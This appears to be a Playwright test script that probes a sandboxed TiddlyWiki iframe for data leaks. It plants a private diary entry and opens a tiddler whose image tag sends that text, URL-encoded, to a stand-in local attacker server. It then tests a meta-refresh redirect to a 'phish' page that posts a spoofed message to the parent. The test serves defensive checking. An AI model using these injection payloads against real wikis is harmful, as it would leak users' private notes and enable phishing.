const http = require("http"), fs = require("fs"), path = require("path");
const { chromium } = require("/home/user/tiddly/node_modules/playwright");
const site = path.resolve(__dirname, "../site");
const hits = [];
const serve = (handler) => new Promise((r) => { const s = http.createServer(handler).listen(0, "127.0.0.1", () => r(s)); });
(async () => {
  const other = await serve((req, res) => {
    hits.push(req.url);
    res.setHeader("content-type", "text/html");
    res.end(`<p>remote page</p><script>parent.postMessage({type:"tiddly:open-sync",from:"remote"},"*")</script>`);
  });
  const far = `http://127.0.0.1:${other.address().port}`;
  const app = await serve((req, res) => {
    const p = req.url.split("?")[0];
    if (p === "/") {
      res.setHeader("content-type", "text/html");
      // Same sandbox attribute and message filter as Wiki.tsx + messages.ts.
      return res.end(`<iframe aria-label="TiddlyWiki" sandbox="allow-scripts allow-same-origin allow-modals allow-forms" src="/wiki/index.html" style="width:900px;height:700px"></iframe>
<script>window.got=[];addEventListener("message",e=>{const w=document.querySelector("iframe").contentWindow;if(e.source===w&&e.data&&e.data.from==="remote")got.push(e.data.type)})</script>`);
    }
    const file = path.join(site, p);
    if (!file.startsWith(site) || !fs.existsSync(file)) { res.statusCode = 404; return res.end(); }
    res.setHeader("content-type", file.endsWith(".js") ? "application/javascript" : "text/html; charset=utf-8");
    fs.createReadStream(file).pipe(res);
  });
  const browser = await chromium.launch();
  const page = await browser.newPage();
  await page.route(/^https?:\/\/(?!127\.0\.0\.1)/, (r) => r.abort());
  await page.goto(`http://127.0.0.1:${app.address().port}/`);
  const frame = () => page.frames()[1];
  await page.waitForFunction(() => { const w = document.querySelector("iframe").contentWindow; return w.$tw && w.$tw.rootWidget && w.document.querySelector(".tc-story-river, .tc-page-container"); }, null, { timeout: 60000 });
  await page.waitForTimeout(1500);
  const open = (fields) => frame().evaluate((f) => { $tw.wiki.addTiddler(f); $tw.wiki.addTiddler({ title: "$:/StoryList", list: [f.title] }); }, fields);
  await frame().evaluate(() => $tw.wiki.addTiddler({ title: "Diary", text: "my private diary line" }));
  await open({ title: "Innocent", text: `Hello\n\n<img width="1" height="1" src={{{ [[Diary]get[text]encodeuricomponent[]addprefix[${far}/leak?d=]] }}}/>` });
  await page.waitForTimeout(1500);
  console.log("EXFIL hits:", hits);
  await open({ title: "Welcome", text: `<meta http-equiv="refresh" content="0;url=${far}/phish"/>` });
  await page.waitForTimeout(2500);
  console.log("REFRESH frame url:", page.frames()[1].url());
  console.log("REFRESH shell accepted from remote page:", await page.evaluate(() => got));
  await browser.close(); app.close(); other.close();
})().catch((e) => { console.error(e.message); process.exit(1); });
